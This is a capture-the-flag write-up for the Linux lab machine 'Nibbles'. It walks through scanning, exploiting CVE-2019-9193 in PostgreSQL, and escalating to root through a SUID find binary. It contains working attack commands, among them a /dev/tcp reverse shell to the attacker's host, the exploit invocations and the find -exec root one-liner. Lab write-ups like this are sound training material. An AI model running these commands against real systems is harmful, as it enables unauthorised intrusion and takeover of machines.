---
title: "Nibbles - Writeup"
linkTitle: "Nibbles"
weight: 4
featured: true
platform: "PG"
name: "Nibbles"
os: "Linux"
difficulty: "Easy"
release: "N/A"
ip: "192.168.235.47"
# Drop a real avatar at static/img/pg/nibbles.png and uncomment:
# avatar: "/img/pg/nibbles.png"
tags: ["linux", "postgresql", "cve-2019-9193", "copy-from-program", "suid", "find"]
description: "Easy Linux box exposing PostgreSQL directly. CVE-2019-9193 abuses the COPY FROM PROGRAM feature for unauthenticated command execution as postgres, and a SUID find binary hands over root."
---

{{< htb name="Nibbles" os="Linux" difficulty="Easy" ip="192.168.235.47" platform="PG" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 192.168.235.47
```
```
Open 192.168.235.47:21
Open 192.168.235.47:22
Open 192.168.235.47:80
Open 192.168.235.47:5437
```

```
(root㉿kali)# nmap 192.168.235.47 -p21,22,60,5437 -sCV
```
```
PORT     STATE    SERVICE    VERSION
21/tcp   open     ftp        vsftpd 3.0.3
22/tcp   open     ssh        OpenSSH 7.9p1 Debian 10+deb10u2
5437/tcp open     postgresql PostgreSQL DB 11.3 - 11.9
| ssl-cert: Subject: commonName=debian
```

A PostgreSQL instance exposed directly on a non-default port, **11.3 to 11.9**, a version range with a well-known unauthenticated RCE.

## Enumeration

```
(root㉿kali)# searchsploit postgresql 11
```

PostgreSQL 11 before 11.7 is affected by **CVE-2019-9193**, which abuses the `COPY ... FROM PROGRAM` SQL feature. Any user able to run arbitrary SQL against the database, including without prior authentication on some configurations, can use it to execute OS commands as the `postgres` service account.

```
(root㉿kali)# git clone https://github.com/b4keSn4ke/CVE-2019-9193
(root㉿kali)# cd CVE-2019-9193
```

## Initial Foothold

```
(root㉿kali)# python cve-2019-9193.py -i 192.168.235.47 -p 5437 -c 'echo "sh -i >& /dev/tcp/192.168.45.170/5437 0>&1" > /tmp/shell.sh'
(root㉿kali)# python cve-2019-9193.py -i 192.168.235.47 -p 5437 -c '/bin/bash /tmp/shell.sh'
```

The exploit writes a reverse shell script to disk through `COPY FROM PROGRAM`, then triggers it with a second call.

```
(root㉿kali)# rlwrap nc -lvnp 5437
```
```
listening on [any] 5437 ...
connect to [192.168.45.170] from (UNKNOWN) [192.168.235.47] 47180
can't access tty; job control turned off
```

```
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

A shell lands as `postgres`. Grab the user flag.

```
postgres@nibbles:/home/wilson$ cat local.txt
```
```
g628547cb388d1b73d1eefb38204021f
```

## Privilege Escalation

```
postgres@nibbles:/home/wilson$ find / -user root -perm -4000 2>/dev/null
```
```
/usr/bin/find
/usr/bin/sudo
/usr/bin/mount
/usr/bin/umount
```

`/usr/bin/find` itself carries the SUID bit. `find`'s `-exec` flag runs an arbitrary command, and with `-p` on the spawned shell preserves the privileged effective UID instead of dropping it, a documented GTFOBins primitive for SUID `find`.

```
postgres@nibbles:/home/wilson$ find . -exec /bin/sh -p \; -quit
```
```
# whoami
root
```

```
# cd /root
# cat proof.txt
```
```
1d124a4ba5a5ee1bcfe04f8d05c072f1
```

## Lessons learned

- PostgreSQL exposed directly to the network, especially on a non-standard port like 5437, is worth version-fingerprinting immediately. The 11.3 to 11.9 range is a direct match for CVE-2019-9193, no credential brute-forcing needed first.
- `COPY ... FROM PROGRAM` is PostgreSQL's own documented feature for piping command output into a table, which is exactly why it's dangerous when reachable, it isn't a bug being triggered, it's a legitimate SQL feature executing OS commands by design.
- A SUID bit on `/usr/bin/find` is a direct root path through its own `-exec` flag with `-p`, no custom payload or compilation needed, just the GTFOBins-documented one-liner.
- Checking `find / -user root -perm -4000` is one of the cheapest privesc checks available and should run early, it surfaced the entire path to root here in a single command.
